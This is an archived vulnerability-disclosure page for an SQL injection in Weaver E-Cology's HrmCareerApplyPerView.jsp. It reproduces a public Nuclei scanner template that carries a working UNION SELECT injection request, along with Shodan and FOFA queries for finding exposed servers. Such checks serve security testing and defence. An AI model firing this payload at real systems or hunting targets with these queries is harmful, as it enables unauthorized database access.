---
title: 'weaver-ecology-hrmcareer-sqli: Weaver E-Cology HrmCareerApplyPerView - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-Cology HrmCareer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-hrmcareer-sqli.yaml
biupoc_url: https://poc.biu.life/ti/6jCbjxRrKuTIV_yj_qOuDDn6bCG_JSJ0S1BFV4D7wWzpF3GdHE3WPE-_UbCL7py0j2uQBwk3QcQ8zDNklZCntJ31xgl2IskMnsfzFxdm19DtILTrYvc_12pO8ZbV9WOFCA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-hrmcareer-sqli.yaml
- https://github.com/coldrainh/nuclei-ByMyself/blob/main/ecology-HrmCareerApplyPerView-sql.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_260.html
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0173338
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_610.html
---

# weaver-ecology-hrmcareer-sqli: Weaver E-Cology HrmCareerApplyPerView - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6jCbjxRrKuTIV_yj_qOuDDn6bCG_JSJ0S1BFV4D7wWzpF3GdHE3WPE-_UbCL7py0j2uQBwk3QcQ8zDNklZCntJ31xgl2IskMnsfzFxdm19DtILTrYvc_12pO8ZbV9WOFCA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-Cology HrmCareer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the HrmCareerApplyPerView.jsp file of Panwei OA E-Cology. An attacker can obtain sensitive files in the server database through the vulnerability.

## PoC

```yaml
id: weaver-ecology-hrmcareer-sqli

info:
  name: Weaver E-Cology HrmCareerApplyPerView - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    There is a SQL injection vulnerability in the HrmCareerApplyPerView.jsp file of Panwei OA E-Cology. An attacker can obtain sensitive files in the server database through the vulnerability.
  reference:
    - https://github.com/ibaiw/2023Hvv/blob/556de69ffc370fd9827e2cf5027373543e2513d4/%E6%B3%9B%E5%BE%AE%20HrmCareerApplyPerView%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?plain=1#L3
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
    product: e-cology
    vendor: weaver
  tags: ecology,weaver,oa,sqli,vuln

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/pweb/careerapply/HrmCareerApplyPerView.jsp?id=1%20union%20select%201,2,sys.fn_sqlvarbasetostr(HashBytes('MD5','{{num}}')),4,5,6,7"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a7e53b89fb5ffd6dd42ddf631d69d7741f7e6b12fe1242519bc2cdef88856ff90220194253e6cfdcfafa96b8c04f12af9d5754b8689d781e4e82c5e2a28b7f8da2fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-ecology-hrmcareer-sqli-weaver-e-cology-hrmcareerapplyperview-sql-injection.yaml`](../../pocs/2025/2025_weaver-ecology-hrmcareer-sqli-weaver-e-cology-hrmcareerapplyperview-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-hrmcareer-sqli.yaml
- https://github.com/coldrainh/nuclei-ByMyself/blob/main/ecology-HrmCareerApplyPerView-sql.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_260.html
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0173338
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_610.html
